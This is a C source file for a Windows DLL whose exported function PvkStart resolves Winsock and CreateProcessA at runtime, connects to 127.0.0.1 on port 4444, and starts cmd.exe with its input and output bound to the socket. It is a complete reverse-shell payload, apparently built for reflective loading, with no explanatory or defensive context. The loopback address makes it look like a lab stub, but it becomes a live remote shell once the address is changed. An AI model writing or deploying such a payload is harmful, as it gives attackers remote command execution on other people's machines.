#include <windows.h>
__declspec(dllexport) BOOL WINAPI PvkStart(void *base, void *export_rva)
{
    (void)export_rva;
    unsigned char *p = (unsigned char *)base;
    if (p[0] != 'M' || p[1] != 'Z') return FALSE;
    HMODULE k = GetModuleHandleA("kernel32.dll");
    HMODULE w = LoadLibraryA("ws2_32.dll");
    if (!k || !w) return FALSE;
    typedef int   (__stdcall *pWSA)(WORD, void *);
    typedef void *( __stdcall *pSoc)(int, int, int);
    typedef int   (__stdcall *pCon)(void *, void *, int);
    typedef int   (__stdcall *pSen)(void *, const char *, int, int);
    typedef int   (__stdcall *pCls)(void *);
    typedef BOOL  (__stdcall *pProc)(void *, char *, void *, void *, BOOL, unsigned long, void *, char *, void *, void *);
    pWSA  WSAStartup  = (pWSA )GetProcAddress(w, "WSAStartup");
    pSoc  socket_     = (pSoc )GetProcAddress(w, "socket");
    pCon  connect_    = (pCon )GetProcAddress(w, "connect");
    pSen  send_       = (pSen )GetProcAddress(w, "send");
    pCls  closesock   = (pCls )GetProcAddress(w, "closesocket");
    pProc CreateProcA = (pProc)GetProcAddress(k, "CreateProcessA");
    if (!WSAStartup || !socket_ || !connect_ || !send_ || !closesock || !CreateProcA) return FALSE;
    char wsadata[512];
    WSAStartup(0x0202, wsadata);
    unsigned char sin[16] = {0};
    *(unsigned short *)(sin + 0) = 2;
    *(unsigned short *)(sin + 2) = (unsigned short)4444;
    sin[4] = 127; sin[5] = 0; sin[6] = 0; sin[7] = 1;
    void *s = socket_(2, 1, 0);
    if (!s || connect_(s, sin, 16) != 0) { if (s) closesock(s); return FALSE; }
    send_(s, "pvk connected\r\n", 15, 0);
    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof si;
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdInput = si.hStdOutput = si.hStdError = (HANDLE)s;
    CreateProcA(0, (char *)"cmd.exe", 0, 0, TRUE, 0, 0, 0, &si, &pi);
    WaitForSingleObject(pi.hProcess, INFINITE);
    closesock(s);
    return TRUE;
}
